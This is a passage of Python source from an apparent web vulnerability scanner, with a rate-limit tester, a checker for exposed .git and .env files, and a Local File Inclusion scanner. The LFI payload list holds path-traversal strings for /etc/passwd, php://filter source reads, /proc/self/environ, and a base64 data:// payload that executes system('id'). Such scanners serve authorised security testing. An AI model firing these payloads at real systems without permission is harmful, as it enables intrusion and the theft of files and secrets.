            statuses.append(resp.status_code)
            if resp.status_code == 429:
                if blocked_at is None:
                    blocked_at = i + 1
                    log(f"[+] Rate limited at request #{i+1} (HTTP 429)", "ok")
                    retry_after = resp.headers.get("Retry-After", "not specified")
                    log(f"  Retry-After: {retry_after}", "info")
            elif resp.status_code in (403, 503) and i > 5:
                if blocked_at is None:
                    blocked_at = i + 1
                    log(f"[+] Blocked at request #{i+1} (HTTP {resp.status_code})", "ok")
        except requests.RequestException:
            statuses.append(0)

    rate_limited = blocked_at is not None
    if not rate_limited:
        log(f"[!] No rate limiting detected after {len(statuses)} requests!", "warn")
    else:
        log(f"[+] Rate limiting kicks in at request #{blocked_at}", "ok")

    sess.close()
    return {"total_sent": len(statuses), "rate_limited": rate_limited,
            "blocked_at": blocked_at,
            "status_distribution": {s: statuses.count(s) for s in set(statuses)}}


# ---------------------------------------------------------------------------
# 20. Git Exposure Checker
# ---------------------------------------------------------------------------
GIT_PATHS = [
    ".git/HEAD", ".git/config", ".git/index", ".git/COMMIT_EDITMSG",
    ".git/description", ".git/info/refs", ".git/packed-refs",
    ".git/logs/HEAD", ".git/refs/heads/main", ".git/refs/heads/master",
    ".gitignore", ".env", ".env.local", ".env.production",
]


def git_exposure_check(url: str, log: Logger) -> list[dict]:
    """Check if .git directory is exposed on a web server."""
    import requests
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    url = url.rstrip("/") + "/"
    log(f"[*] Git exposure check on {url}", "cyan")
    found: list[dict] = []
    sess = requests.Session()
    sess.headers.update(merge_auth())
    sess.cookies.update(auth_cookies())

    for path in GIT_PATHS:
        if _should_stop():
            break
        target = url + path
        try:
            resp = sess.get(target, timeout=REQUEST_TIMEOUT)
        except requests.RequestException:
            continue

        if resp.status_code == 200 and len(resp.content) > 0:
            content = resp.text[:500]
            # Validate it's actually git content
            is_git = False
            if path == ".git/HEAD" and "ref:" in content:
                is_git = True
            elif path == ".git/config" and "[core]" in content:
                is_git = True
            elif path == ".git/index" and resp.content[:4] == b"DIRC":
                is_git = True
            elif path.startswith(".env") and "=" in content:
                is_git = True
            elif "commit" in content or "tree" in content or "ref" in content:
                is_git = True

            if is_git:
                log(f"[+] {target} — EXPOSED!", "err")
                log(f"    Preview: {content[:100]}", "info")
                found.append({"path": path, "url": target,
                              "preview": content[:200]})

    if found:
        log(f"[!] {len(found)} sensitive file(s) exposed — source code leak!", "err")
    else:
        log("[+] No git exposure detected", "ok")
    sess.close()
    return found


# ---------------------------------------------------------------------------
# 30. Local File Inclusion (LFI) Scanner
# ---------------------------------------------------------------------------
LFI_PAYLOADS = [
    "../../../etc/passwd",
    "....//....//....//etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    "....\\\\....\\\\....\\\\windows\\win.ini",
    "/etc/passwd",
    "C:\\Windows\\win.ini",
    "/etc/passwd%00",
    "..%2f..%2f..%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "file:///etc/passwd",
    "/proc/self/environ",
    "/var/log/apache2/access.log",
    "expect://id",
    "data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==",
]

LFI_INDICATORS = [
    "root:", "[extensions]", "for 16-bit app support",
    "daemon:", "www-data", "bin/bash", "Windows",
    "PD9waH",  # base64 encoded PHP
]


def lfi_scan(url: str, param: str, log: Logger) -> list[dict]:
    """Test URL parameters for Local File Inclusion."""
    import requests
    from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    parsed = urlparse(url)
    params = dict(parse_qsl(parsed.query))

    if param and param not in params:
        params[param] = ""

    target_param = param or next(iter(params), None)
    if not target_param:
        log("[-] No parameter to test", "err")
        return []

    log(f"[*] LFI scan on {url} — parameter: {target_param}", "cyan")
    findings: list[dict] = []
    sess = requests.Session()
    sess.headers.update(merge_auth())
    sess.cookies.update(auth_cookies())

    for payload in LFI_PAYLOADS:
        if _should_stop():
            break
        mut = dict(params)
        mut[target_param] = payload
        test_url = urlunparse(parsed._replace(query=urlencode(mut, safe="")))
        try:
            resp = sess.get(test_url, timeout=REQUEST_TIMEOUT)
        except requests.RequestException:
            continue

        body = resp.text[:5000]
        hits = [ind for ind in LFI_INDICATORS if ind in body]
        if hits:
            log(f"[+] {payload[:50]} → VULNERABLE ({', '.join(hits)})", "err")
            findings.append({"payload": payload, "status": resp.status_code,
                             "indicators": hits, "preview": body[:200]})
        else:
            log(f"  {payload[:50]} → no indicators", "muted")

    log(f"[*] {len(findings)} LFI indicator(s)", "warn" if findings else "ok")
    sess.close()
    session_set("last_lfi_result", findings)
    return findings


# ===========================================================================
